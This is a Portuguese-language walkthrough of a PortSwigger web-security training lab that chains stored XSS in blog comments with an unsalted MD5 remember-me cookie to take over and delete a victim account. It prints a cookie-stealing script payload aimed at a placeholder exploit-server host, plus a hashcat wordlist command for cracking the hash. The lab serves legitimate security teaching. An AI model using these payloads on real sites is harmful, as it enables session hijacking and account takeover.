# Lab 10 — Offline Password Cracking

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/authentication/other-mechanisms/lab-offline-password-cracking
**Categoria:** Authentication

## Objetivo
Roubar o cookie de Carlos via XSS armazenado, crackear o hash MD5 da senha offline e deletar a conta de Carlos.

## Vulnerabilidade
Duas vulnerabilidades encadeadas:
1. XSS armazenado na seção de comentários do blog — permite injetar JavaScript que roda no navegador de qualquer visitante
2. Cookie "stay-logged-in" com hash MD5 da senha sem salt — permite recuperar a senha a partir do hash

## Credenciais
- Conta própria: `wiener:peter`
- Vítima: `carlos` (cookie roubado via XSS)

## Passos para resolver
1. Fazer login com `wiener:peter` e analisar a estrutura do cookie `stay-logged-in` (Base64 → `username:md5(senha)`)
2. Identificar a vulnerabilidade XSS nos comentários do blog (campo sem sanitização)
3. Postar comentário com payload XSS para exfiltrar o cookie:
   ```javascript
   <script>document.location='//SEU-EXPLOIT-SERVER.exploit-server.net/'+document.cookie</script>
   ```
4. Acessar o access log do exploit server para capturar o cookie de Carlos (quando ele visitar o blog)
5. Decodificar Base64 do cookie: `carlos:HASH_MD5`
6. Crackear o hash MD5 offline:
   ```bash
   hashcat -a 0 -m 0 hash.txt rockyou.txt
   ```
   Ou usar site de lookup reverso de hash (crackstation.net, md5decrypt.net)
7. Fazer login como Carlos com a senha descoberta
8. Acessar "My account" e deletar a conta

## Payload / Exploit
```javascript
<script>document.location='https://SEU-EXPLOIT-SERVER.exploit-server.net/log?cookie='+document.cookie</script>
```

```bash
# Cracking offline
hashcat -a 0 -m 0 hash.txt rockyou.txt

# Resultado esperado
HASH:senha_em_texto_claro
```

## Por que funciona
O XSS armazenado executa no contexto do domínio da aplicação, tendo acesso ao `document.cookie` (o cookie `stay-logged-in` não tem flag `HttpOnly`). O payload redireciona o navegador da vítima para o exploit server, incluindo o cookie na URL — que fica registrado no access log. O hash MD5 sem salt é trivialmente quebrável com rainbow tables ou wordlists, pois MD5 é computacionalmente rápido (bilhões de hashes por segundo com GPU).
